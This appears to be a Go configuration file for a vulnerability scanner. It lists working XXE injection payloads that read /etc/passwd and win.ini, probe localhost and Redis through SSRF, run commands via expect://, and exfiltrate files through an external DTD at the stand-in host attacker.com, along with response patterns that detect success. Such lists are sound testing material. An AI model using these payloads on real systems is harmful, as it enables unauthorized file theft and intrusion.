// Package config: xxe.go XXE 攻击 Payload。
package config

// XXEPayloads XXE 攻击 Payload
var XXEPayloads = []string{
	`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY>
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>`,
	`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY>
  <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<foo>&xxe;</foo>`,
	`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY>
  <!ENTITY xxe SYSTEM "http://127.0.0.1:80">
]>
<foo>&xxe;</foo>`,
	`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<foo/>`,
	`<?xml version="1.0"?>
<!DOCTYPE data [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>
<data>&send;</data>`,
	`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "expect://id">
]>
<foo>&xxe;</foo>`,
	`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
]>
<foo>&xxe;</foo>`,
	`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_INFO">
]>
<foo>&xxe;</foo>`,
}

// XXEContentTypes XXE 易发的 Content-Type
var XXEContentTypes = []string{
	"application/xml",
	"text/xml",
	"application/soap+xml",
	"application/xhtml+xml",
	"image/svg+xml",
	"application/atom+xml",
	"application/rss+xml",
}

// XXEIndicatorPatterns XXE 漏洞指示特征
var XXEIndicatorPatterns = []string{
	"root:x:0:0:",
	"[boot loader]",
	"daemon:",
	"bin:",
	"[fonts]",
	"[extensions]",
}

// XXEErrorPatterns XXE 错误特征
var XXEErrorPatterns = []string{
	"XML parsing error",
	"XML document structures must start",
	"Entity resolution failed",
	"failed to load external entity",
	"DOCTYPE",
	"ENTITY",
}
